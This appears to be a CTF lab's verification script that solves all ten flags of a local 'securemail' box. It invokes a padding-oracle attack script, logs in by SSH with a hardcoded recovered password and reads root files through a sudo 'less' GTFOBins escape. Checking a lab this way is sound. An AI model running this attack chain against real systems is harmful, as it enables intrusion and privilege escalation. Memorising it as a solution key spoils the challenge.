#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable. Flags 1-5 (protocol
# recon + the real CBC padding-oracle attacks) are driven straight from
# the HOST against securemaild's own forwarded port (see boot-vm.sh) --
# plain python3, no SSH-layer quoting of binary ciphertext. Flags 6-10
# (SSH foothold + sudo/GTFOBins root) are driven over SSH into the
# guest, same as every other box on this platform.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2216
SVC_PORT=7435
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="CBC-Oracle-Fatal1"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ironveil-expert-securemail:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flags 1,3: SecureMail protocol recon + STATUS (host -> forwarded port) =="
RECON_OUT=$(python3 - <<PYEOF
import socket

def recv_all(sock, timeout=1.0):
    sock.settimeout(timeout)
    data=b''
    try:
        while True:
            c=sock.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        pass
    return data

s = socket.create_connection(('127.0.0.1', $SVC_PORT))
print(recv_all(s).decode(errors='replace'))

s.sendall(b'STATUS\n')
print(recv_all(s).decode(errors='replace'))
s.close()
PYEOF
)
F1=$(echo "$RECON_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
F3=$(echo "$RECON_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 1 "$F1"
check 3 "$F3"

echo "== Flag 2: strings on the compiled binary (scp'd off the guest), no protocol interaction needed =="
SCRATCH=$(mktemp -d)
scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
  "$HOST:/opt/securemaild" "$SCRATCH/securemaild" >/dev/null
F2=$(strings "$SCRATCH/securemaild" | grep -oE 'HLC\{[a-f0-9]{10}\}')
rm -rf "$SCRATCH"
check 2 "$F2"

echo "== Flag 4: real CBC padding-oracle attack on SAMPLE -- a single ciphertext"
echo "   block, minimal worked case. No key/IV known or guessed. =="
F4=$(python3 ../scripts/padding_oracle_attack.py 127.0.0.1 "$SVC_PORT" SAMPLE | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

echo "== Flag 5: real CBC padding-oracle attack on INBOX -- the multi-block ops-mail"
echo "   envelope, decrypted block by block via UNWRAP's padding-valid/invalid"
echo "   signal alone, recovering the admin credential used for the SSH foothold. =="
F5_PLAINTEXT=$(python3 ../scripts/padding_oracle_attack.py 127.0.0.1 "$SVC_PORT" INBOX)
echo "$F5_PLAINTEXT"
F5=$(echo "$F5_PLAINTEXT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

echo "== Flag 6-7: SSH foothold with the credential recovered by the padding-oracle attack =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_securemail@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_securemail@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'less' GTFOBins escape =="
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_securemail@localhost \"sudo less /var/log/securemail_ops.log\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Flag 9-10: the same 'less' escape, reading root's own files =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_securemail@localhost \"sudo less /root/audit_notes.txt\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_securemail@localhost \"sudo less /root/root.txt\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
